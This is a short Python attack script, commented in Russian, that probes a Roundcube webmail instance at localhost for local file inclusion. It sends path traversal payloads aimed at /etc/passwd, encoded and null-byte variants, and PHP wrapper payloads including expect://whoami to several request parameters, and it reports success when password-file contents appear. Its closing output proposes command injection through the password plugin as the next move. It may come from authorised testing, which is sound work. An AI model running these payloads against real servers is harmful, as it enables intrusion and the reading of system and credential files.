#!/usr/bin/env python3
"""
Тестирование LFI векторов в Roundcube
"""
import requests
import re

TARGET = "http://localhost:8080"

print("="*60)
print("ТЕСТИРОВАНИЕ LFI ВЕКТОРОВ")
print("="*60)

# Получаем токен
s = requests.Session()
r = s.get(TARGET)
token = re.search(r'name="_token" value="([^"]+)"', r.text)

if not token:
    print("[!] Failed to get token")
    exit(1)

token = token.group(1)

# LFI payloads для тестирования
payloads = [
    # Path traversal
    "../../../../etc/passwd",
    "....//....//....//etc/passwd",
    "..%2f..%2f..%2f..%2fetc%2fpasswd",
    
    # PHP wrappers
    "php://filter/convert.base64-encode/resource=/etc/passwd",
    "php://input",
    "expect://whoami",
    
    # Null byte (старые PHP)
    "../../../../etc/passwd%00",
]

# Параметры для тестирования
params_to_test = [
    "_skin",
    "_lang",  
    "_file",
    "_plugin",
    "_template",
]

print("\n[*] Тестирую параметры на LFI...")

for param in params_to_test:
    print(f"\n[*] Тестирую параметр: {param}")
    
    for payload in payloads[:3]:  # Только первые 3 для скорости
        url = f"{TARGET}/?{param}={payload}"
        
        try:
            r = s.get(url, timeout=5)
            
            # Признаки успешного LFI
            if "root:x:0:0" in r.text:
                print(f"  [!!! CRITICAL] LFI НАЙДЕН!")
                print(f"  Параметр: {param}")
                print(f"  Payload: {payload}")
                print(f"  URL: {url}")
                break
            elif "<?php" in r.text or "<?=" in r.text:
                print(f"  [!] Возможен LFI (видны PHP теги)")
            elif r.status_code == 200 and len(r.text) > 100:
                print(f"  [+] Ответ: {r.status_code}, Length: {len(r.text)}")
        except Exception as e:
            print(f"  [!] Ошибка: {e}")

print("\n" + "="*60)
print("ВЫВОД:")
print("="*60)
print("""
Если LFI не найден:
- Параметры фильтруются
- realpath() блокирует traversal
- whitelist на допустимые значения

Альтернатива: Command Injection через password plugin
""")

